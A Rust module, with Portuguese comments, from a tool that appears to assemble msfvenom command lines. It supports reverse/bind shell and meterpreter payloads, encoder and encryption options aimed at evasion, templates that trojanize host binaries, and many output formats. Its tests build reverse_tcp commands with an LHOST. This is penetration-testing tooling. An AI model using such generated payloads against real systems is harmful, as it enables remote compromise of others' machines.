//! Monta a chamada do `msfvenom` a partir de um payload e um formulário (lógica
//! pura, testada). Nada aqui roda processo: `main` é quem chama o msfvenom.
//!
//! Uso autorizado apenas. O venomscope prepara o comando e grava o arquivo em
//! Documentos/venomscope/saida; a responsabilidade pelo uso é de quem o roda.

/// Formato de saída (`-f`) e a extensão sugerida para o arquivo.
pub const FORMATS: &[(&str, &str)] = &[
    ("exe", "exe"),
    ("elf", "elf"),
    ("raw", "bin"),
    ("python", "py"),
    ("c", "c"),
    ("dll", "dll"),
    ("elf-so", "so"),
    ("macho", "macho"),
    ("psh", "ps1"),
    ("powershell", "ps1"),
    ("psh-cmd", "ps1"),
    ("hta-psh", "hta"),
    ("vba", "vba"),
    ("vbs", "vbs"),
    ("war", "war"),
    ("jar", "jar"),
    ("jsp", "jsp"),
    ("asp", "asp"),
    ("aspx", "aspx"),
    ("msi", "msi"),
    ("exe-service", "exe"),
    ("csharp", "cs"),
    ("ruby", "rb"),
    ("perl", "pl"),
    ("bash", "sh"),
    ("hex", "txt"),
    ("base64", "txt"),
];

/// Tipos de criptografia/codificação do shellcode (`--encrypt`); índice 0 = sem.
pub const ENCRYPTS: &[&str] = &["nenhum", "xor", "base64", "rc4", "aes256"];

/// Encoders mais usados; o índice 0 é "sem encoder".
pub const ENCODERS: &[&str] = &[
    "nenhum",
    "x86/shikata_ga_nai",
    "x64/xor",
    "x64/xor_dynamic",
    "x64/zutto_dekiru",
    "x86/call4_dword_xor",
    "x86/countdown",
    "cmd/powershell_base64",
    "cmd/base64",
    "php/base64",
    "generic/none",
];

/// Arquitetura (`-a`); o índice 0 deixa o padrão do payload.
pub const ARCHS: &[&str] = &[
    "padrão", "x86", "x64", "armle", "aarch64", "mipsle", "mipsbe", "cmd", "php", "python", "java",
];

/// Plataforma (`--platform`); o índice 0 deixa o padrão do payload.
pub const PLATFORMS: &[&str] = &[
    "padrão", "windows", "linux", "osx", "unix", "php", "python", "java", "android", "nodejs",
];

/// Um campo do formulário de geração.
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum FieldId {
    /// Opção do datastore (LHOST, LPORT, ...) pelo índice em `Build::opts`.
    Opt(usize),
    Format,
    Encoder,
    Arch,
    Platform,
    Iter,
    Bad,
    // evasão / tamanho
    Smallest,
    Space,
    EncSpace,
    Nops,
    PadNops,
    // template e injeção
    Template,
    Keep,
    AddCode,
    VarName,
    // criptografia
    Encrypt,
    EncKey,
    EncIv,
    // binário de serviço / windows
    ServiceName,
    SecName,
    Out,
}

impl FieldId {
    /// Campos que ←→ percorrem; os demais abrem edição de texto.
    pub fn is_choice(self) -> bool {
        matches!(
            self,
            FieldId::Format
                | FieldId::Encoder
                | FieldId::Arch
                | FieldId::Platform
                | FieldId::Encrypt
                | FieldId::Smallest
                | FieldId::PadNops
                | FieldId::Keep
        )
    }
}

/// Uma linha do formulário: cabeçalho de grupo ou campo.
pub enum Item {
    Group(&'static str),
    Field {
        id: FieldId,
        label: String,
        value: String,
        choice: bool,
        required: bool,
    },
}

/// Estado de uma geração: o payload escolhido e os parâmetros do msfvenom.
#[derive(Clone, Debug)]
pub struct Build {
    /// Nome do payload SEM o prefixo `payload/` (é o que o `-p` recebe).
    pub payload: String,
    /// Opções do datastore (nome, valor), já na ordem de exibição.
    pub opts: Vec<(String, String)>,
    pub format: usize,
    pub encoder: usize,
    pub arch: usize,
    pub platform: usize,
    pub iterations: String,
    pub badchars: String,
    pub smallest: bool,
    pub space: String,
    pub encoder_space: String,
    pub nops: String,
    pub pad_nops: bool,
    pub template: String,
    pub keep: bool,
    pub add_code: String,
    pub var_name: String,
    pub encrypt: usize,
    pub encrypt_key: String,
    pub encrypt_iv: String,
    pub service_name: String,
    pub sec_name: String,
    pub outfile: String,
}

/// Deriva as opções do datastore pelo nome do payload.
fn opts_for(payload: &str) -> Vec<(String, String)> {
    let p = payload.to_lowercase();
    let o = |n: &str, v: &str| (n.to_string(), v.to_string());
    if p.contains("bind") {
        return vec![o("LPORT", "4444")];
    }
    if p.contains("exec") {
        return vec![o("CMD", "")];
    }
    if p.contains("reverse") || p.contains("meterpreter") || p.contains("shell") {
        return vec![o("LHOST", ""), o("LPORT", "4444")];
    }
    vec![o("LHOST", ""), o("LPORT", "4444")]
}

/// Formato padrão: pela plataforma, o artefato mais comum.
fn guess_format(payload: &str) -> usize {
    let seg = payload.split('/').next().unwrap_or("");
    let name = match seg {
        "windows" => "exe",
        "linux" | "bsd" | "solaris" => "elf",
        "osx" | "apple_ios" => "macho",
        "php" => "raw",
        "python" => "python",
        "java" => "jar",
        "cmd" | "unix" => "bash",
        _ => "raw",
    };
    FORMATS.iter().position(|(f, _)| *f == name).unwrap_or(2)
}

impl Build {
    /// Monta um formulário novo para `fullname` (ex.: `payload/windows/.../reverse_tcp`).
    pub fn new(fullname: &str) -> Build {
        let payload = fullname
            .strip_prefix("payload/")
            .unwrap_or(fullname)
            .to_string();
        let format = guess_format(&payload);
        let opts = opts_for(&payload);
        let outfile = suggest_name(&payload, format);
        Build {
            payload,
            opts,
            outfile,
            platform: 0,
            format,
            encoder: 0,
            arch: 0,
            iterations: "0".into(),
            badchars: String::new(),
            smallest: false,
            space: String::new(),
            encoder_space: String::new(),
            nops: String::new(),
            pad_nops: false,
            template: String::new(),
            keep: false,
            add_code: String::new(),
            var_name: String::new(),
            encrypt: 0,
            encrypt_key: String::new(),
            encrypt_iv: String::new(),
            service_name: String::new(),
            sec_name: String::new(),
        }
    }

    /// As linhas do formulário, em ordem de exibição.
    pub fn items(&self) -> Vec<Item> {
        let mut v = Vec::new();
        v.push(Item::Group("opções do payload"));
        for (i, (n, val)) in self.opts.iter().enumerate() {
            let required = n == "LHOST" || n == "LPORT" || n == "CMD";
            v.push(Item::Field {
                id: FieldId::Opt(i),
                label: n.clone(),
                value: val.clone(),
                choice: false,
                required,
            });
        }
        v.push(Item::Group("formato e codificação"));
        let f = |id, label: &str, value: String, choice| Item::Field {
            id,
            label: label.into(),
            value,
            choice,
            required: false,
        };
        v.push(f(
            FieldId::Format,
            "Formato",
            FORMATS[self.format].0.into(),
            true,
        ));
        v.push(f(
            FieldId::Encoder,
            "Encoder",
            ENCODERS[self.encoder].into(),
            true,
        ));
        v.push(f(
            FieldId::Iter,
            "Iterações",
            self.iterations.clone(),
            false,
        ));
        v.push(f(FieldId::Arch, "Arch", ARCHS[self.arch].into(), true));
        v.push(f(
            FieldId::Platform,
            "Plataforma",
            PLATFORMS[self.platform].into(),
            true,
        ));
        v.push(f(
            FieldId::Bad,
            "Bad chars",
            bad_label(&self.badchars),
            false,
        ));
        let yn = |b: bool| if b { "sim" } else { "não" }.to_string();
        v.push(Item::Group("evasão e tamanho"));
        v.push(f(FieldId::Smallest, "Menor (-)", yn(self.smallest), true));
        v.push(f(FieldId::Space, "Espaço", self.space.clone(), false));
        v.push(f(
            FieldId::EncSpace,
            "Espaço enc.",
            self.encoder_space.clone(),
            false,
        ));
        v.push(f(FieldId::Nops, "Nopsled", self.nops.clone(), false));
        v.push(f(FieldId::PadNops, "Pad nops", yn(self.pad_nops), true));
        v.push(Item::Group("template e injeção"));
        v.push(f(FieldId::Template, "Template", self.template.clone(), false));
        v.push(f(FieldId::Keep, "Manter (-k)", yn(self.keep), true));
        v.push(f(FieldId::AddCode, "Add code", self.add_code.clone(), false));
        v.push(f(FieldId::VarName, "Var name", self.var_name.clone(), false));
        v.push(Item::Group("criptografia"));
        v.push(f(
            FieldId::Encrypt,
            "Encrypt",
            ENCRYPTS[self.encrypt].into(),
            true,
        ));
        v.push(f(FieldId::EncKey, "Chave", self.encrypt_key.clone(), false));
        v.push(f(FieldId::EncIv, "IV", self.encrypt_iv.clone(), false));
        v.push(Item::Group("binário de serviço"));
        v.push(f(
            FieldId::ServiceName,
            "Serviço",
            self.service_name.clone(),
            false,
        ));
        v.push(f(FieldId::SecName, "Seção", self.sec_name.clone(), false));
        v.push(Item::Group("arquivo"));
        v.push(Item::Field {
            id: FieldId::Out,
            label: "Arquivo".into(),
            value: self.outfile.clone(),
            choice: false,
            required: true,
        });
        v
    }

    /// Avança (ou volta) a escolha de um campo de ciclo.
    pub fn cycle(&mut self, id: FieldId, dir: isize) {
        let step =
            |cur: usize, len: usize| ((cur as isize + dir).rem_euclid(len as isize)) as usize;
        match id {
            FieldId::Format => {
                let old_ext = FORMATS[self.format].1;
                self.format = step(self.format, FORMATS.len());
                // acompanha a extensão só se o nome ainda era o sugerido
                let base = self
                    .outfile
                    .strip_suffix(&format!(".{old_ext}"))
                    .map(str::to_string);
                if let Some(b) = base {
                    self.outfile = format!("{b}.{}", FORMATS[self.format].1);
                }
            }
            FieldId::Encoder => self.encoder = step(self.encoder, ENCODERS.len()),
            FieldId::Arch => self.arch = step(self.arch, ARCHS.len()),
            FieldId::Platform => self.platform = step(self.platform, PLATFORMS.len()),
            FieldId::Encrypt => self.encrypt = step(self.encrypt, ENCRYPTS.len()),
            FieldId::Smallest => self.smallest = !self.smallest,
            FieldId::PadNops => self.pad_nops = !self.pad_nops,
            FieldId::Keep => self.keep = !self.keep,
            _ => {}
        }
    }

    /// Guarda o texto digitado num campo editável.
    pub fn set_text(&mut self, id: FieldId, s: String) {
        match id {
            FieldId::Opt(i) => {
                if let Some(o) = self.opts.get_mut(i) {
                    o.1 = s;
                }
            }
            FieldId::Iter => self.iterations = s,
            FieldId::Bad => self.badchars = s,
            FieldId::Space => self.space = s,
            FieldId::EncSpace => self.encoder_space = s,
            FieldId::Nops => self.nops = s,
            FieldId::Template => self.template = s,
            FieldId::AddCode => self.add_code = s,
            FieldId::VarName => self.var_name = s,
            FieldId::EncKey => self.encrypt_key = s,
            FieldId::EncIv => self.encrypt_iv = s,
            FieldId::ServiceName => self.service_name = s,
            FieldId::SecName => self.sec_name = s,
            FieldId::Out => self.outfile = s,
            _ => {}
        }
    }

    /// Valor atual de um campo editável (para começar a edição).
    pub fn text_of(&self, id: FieldId) -> String {
        match id {
            FieldId::Opt(i) => self.opts.get(i).map(|o| o.1.clone()).unwrap_or_default(),
            FieldId::Iter => self.iterations.clone(),
            FieldId::Bad => self.badchars.clone(),
            FieldId::Space => self.space.clone(),
            FieldId::EncSpace => self.encoder_space.clone(),
            FieldId::Nops => self.nops.clone(),
            FieldId::Template => self.template.clone(),
            FieldId::AddCode => self.add_code.clone(),
            FieldId::VarName => self.var_name.clone(),
            FieldId::EncKey => self.encrypt_key.clone(),
            FieldId::EncIv => self.encrypt_iv.clone(),
            FieldId::ServiceName => self.service_name.clone(),
            FieldId::SecName => self.sec_name.clone(),
            FieldId::Out => self.outfile.clone(),
            _ => String::new(),
        }
    }

    /// Argumentos do msfvenom (sem o nome do programa). `out` é o caminho final do `-o`.
    pub fn argv(&self, out: &str) -> Vec<String> {
        let mut v = vec!["-p".into(), self.payload.clone()];
        for (n, val) in &self.opts {
            if !val.trim().is_empty() {
                v.push(format!("{n}={}", val.trim()));
            }
        }
        if self.arch != 0 {
            v.push("-a".into());
            v.push(ARCHS[self.arch].into());
        }
        if self.platform != 0 {
            v.push("--platform".into());
            v.push(PLATFORMS[self.platform].into());
        }
        if self.encoder != 0 {
            v.push("-e".into());
            v.push(ENCODERS[self.encoder].into());
            if let Ok(n) = self.iterations.trim().parse::<u32>()
                && n > 0
            {
                v.push("-i".into());
                v.push(n.to_string());
            }
        }
        if !self.badchars.trim().is_empty() {
            v.push("-b".into());
            v.push(self.badchars.trim().into());
        }
        fn flag(v: &mut Vec<String>, name: &str, val: &str) {
            if !val.trim().is_empty() {
                v.push(name.into());
                v.push(val.trim().into());
            }
        }
        flag(&mut v, "-s", &self.space);
        flag(&mut v, "--encoder-space", &self.encoder_space);
        flag(&mut v, "-n", &self.nops);
        flag(&mut v, "-x", &self.template);
        flag(&mut v, "-c", &self.add_code);
        flag(&mut v, "-v", &self.var_name);
        flag(&mut v, "--service-name", &self.service_name);
        flag(&mut v, "--sec-name", &self.sec_name);
        if self.encrypt != 0 {
            v.push("--encrypt".into());
            v.push(ENCRYPTS[self.encrypt].into());
            flag(&mut v, "--encrypt-key", &self.encrypt_key);
            flag(&mut v, "--encrypt-iv", &self.encrypt_iv);
        }
        if self.smallest {
            v.push("--smallest".into());
        }
        if self.pad_nops {
            v.push("--pad-nops".into());
        }
        if self.keep {
            v.push("-k".into());
        }
        v.push("-f".into());
        v.push(FORMATS[self.format].0.into());
        v.push("-o".into());
        v.push(out.into());
        v
    }

    /// Uma linha legível do comando, para mostrar e copiar. `out` é o caminho do `-o`.
    pub fn command_line(&self, out: &str) -> String {
        let quote = |s: &str| {
            if s.contains(|c: char| c.is_whitespace() || "\"'$;&|<>\\".contains(c)) {
                format!("'{}'", s.replace('\'', "'\\''"))
            } else {
                s.to_string()
            }
        };
        let args: Vec<String> = self.argv(out).iter().map(|a| quote(a)).collect();
        format!("msfvenom {}", args.join(" "))
    }

    /// Nome dos campos obrigatórios ainda vazios.
    pub fn missing(&self) -> Vec<String> {
        let mut v = Vec::new();
        for (n, val) in &self.opts {
            if (n == "LHOST" || n == "LPORT" || n == "CMD") && val.trim().is_empty() {
                v.push(n.clone());
            }
        }
        if self.outfile.trim().is_empty() {
            v.push("Arquivo".into());
        }
        v
    }
}

/// Mostra os bad chars ou um aviso quando vazio.
fn bad_label(s: &str) -> String {
    if s.trim().is_empty() {
        "nenhum".into()
    } else {
        s.to_string()
    }
}

/// Nome de arquivo sugerido: última parte do payload + extensão do formato.
pub fn suggest_name(payload: &str, format: usize) -> String {
    let leaf: String = payload
        .replace('/', "_")
        .chars()
        .filter(|c| c.is_alphanumeric() || *c == '_')
        .collect();
    format!("{leaf}.{}", FORMATS[format].1)
}

/// Nome de arquivo seguro: sem barra nem `..`; cai no sugerido quando sobra vazio.
pub fn safe_name(raw: &str, fallback: &str) -> String {
    let base: String = raw
        .trim()
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or("")
        .chars()
        .map(|c| {
            if c.is_alphanumeric() || "-_.".contains(c) {
                c
            } else {
                '_'
            }
        })
        .collect();
    let base = base.trim_matches('.').to_string();
    if base.is_empty() {
        fallback.to_string()
    } else {
        base
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn reverse_gets_lhost_and_lport() {
        let b = Build::new("payload/windows/x64/meterpreter/reverse_tcp");
        let names: Vec<_> = b.opts.iter().map(|o| o.0.as_str()).collect();
        assert_eq!(names, ["LHOST", "LPORT"]);
        assert_eq!(b.opts[1].1, "4444");
        assert_eq!(FORMATS[b.format].0, "exe");
    }

    #[test]
    fn bind_drops_lhost() {
        let b = Build::new("payload/windows/x64/meterpreter/bind_tcp");
        let names: Vec<_> = b.opts.iter().map(|o| o.0.as_str()).collect();
        assert_eq!(names, ["LPORT"]);
    }

    #[test]
    fn argv_skips_empty_and_defaults() {
        let mut b = Build::new("payload/linux/x64/shell_reverse_tcp");
        b.set_text(FieldId::Opt(0), "10.0.0.5".into());
        let argv = b.argv("/tmp/out.elf");
        assert_eq!(argv[0], "-p");
        assert_eq!(argv[1], "linux/x64/shell_reverse_tcp");
        assert!(argv.contains(&"LHOST=10.0.0.5".to_string()));
        assert!(argv.contains(&"LPORT=4444".to_string()));
        // encoder/arch/platform ficaram no padrão -> não entram
        assert!(
            !argv
                .iter()
                .any(|a| a == "-e" || a == "-a" || a == "--platform")
        );
        assert_eq!(argv[argv.len() - 4], "-f");
        assert_eq!(argv[argv.len() - 3], "elf");
        assert_eq!(argv[argv.len() - 1], "/tmp/out.elf");
    }

    #[test]
    fn encoder_adds_iterations() {
        let mut b = Build::new("payload/windows/x64/meterpreter/reverse_tcp");
        b.encoder = 1; // shikata
        b.iterations = "3".into();
        let argv = b.argv("/tmp/o.exe");
        let i = argv.iter().position(|a| a == "-e").unwrap();
        assert_eq!(argv[i + 1], "x86/shikata_ga_nai");
        assert!(argv.windows(2).any(|w| w == ["-i", "3"]));
    }

    #[test]
    fn new_flags_reach_argv() {
        let mut b = Build::new("payload/windows/x64/meterpreter/reverse_tcp");
        b.set_text(FieldId::Opt(0), "10.0.0.5".into());
        b.set_text(FieldId::Template, "/tmp/calc.exe".into());
        b.set_text(FieldId::Nops, "16".into());
        b.set_text(FieldId::VarName, "buf".into());
        b.encrypt = 1; // xor
        b.set_text(FieldId::EncKey, "s3cret".into());
        b.smallest = true;
        b.keep = true;
        let argv = b.argv("/tmp/o.exe");
        assert!(argv.windows(2).any(|w| w == ["-x", "/tmp/calc.exe"]));
        assert!(argv.windows(2).any(|w| w == ["-n", "16"]));
        assert!(argv.windows(2).any(|w| w == ["-v", "buf"]));
        assert!(argv.windows(2).any(|w| w == ["--encrypt", "xor"]));
        assert!(argv.windows(2).any(|w| w == ["--encrypt-key", "s3cret"]));
        assert!(argv.iter().any(|a| a == "--smallest"));
        assert!(argv.iter().any(|a| a == "-k"));
        // iv vazio não entra
        assert!(!argv.iter().any(|a| a == "--encrypt-iv"));
    }

    #[test]
    fn bool_fields_toggle_on_cycle() {
        let mut b = Build::new("payload/linux/x64/shell_reverse_tcp");
        assert!(!b.smallest);
        b.cycle(FieldId::Smallest, 1);
        assert!(b.smallest);
        b.cycle(FieldId::Smallest, 1);
        assert!(!b.smallest);
    }

    #[test]
    fn missing_lists_empty_required() {
        let b = Build::new("payload/windows/x64/meterpreter/reverse_tcp");
        let m = b.missing();
        assert!(m.contains(&"LHOST".to_string()));
        assert!(!m.contains(&"LPORT".to_string())); // vem com 4444
        assert!(!m.contains(&"Arquivo".to_string())); // vem sugerido
    }

    #[test]
    fn command_line_quotes_badchars() {
        let mut b = Build::new("payload/windows/x64/meterpreter/reverse_tcp");
        b.set_text(FieldId::Opt(0), "10.0.0.5".into());
        b.badchars = "\\x00\\x0a".into();
        let line = b.command_line("/tmp/o.exe");
        assert!(line.starts_with("msfvenom -p windows/x64/meterpreter/reverse_tcp"));
        assert!(line.contains("-b '\\x00\\x0a'"));
    }

    #[test]
    fn format_change_follows_the_extension() {
        let mut b = Build::new("payload/windows/x64/meterpreter/reverse_tcp");
        assert!(b.outfile.ends_with(".exe"));
        while FORMATS[b.format].0 != "elf" {
            b.cycle(FieldId::Format, 1);
        }
        assert!(b.outfile.ends_with(".elf"), "veio {}", b.outfile);
    }

    #[test]
    fn safe_name_cannot_escape() {
        assert_eq!(safe_name("../../etc/passwd", "x.bin"), "passwd");
        assert_eq!(safe_name("  ", "x.bin"), "x.bin");
        assert_eq!(safe_name("loja web.exe", "x.bin"), "loja_web.exe");
    }
}
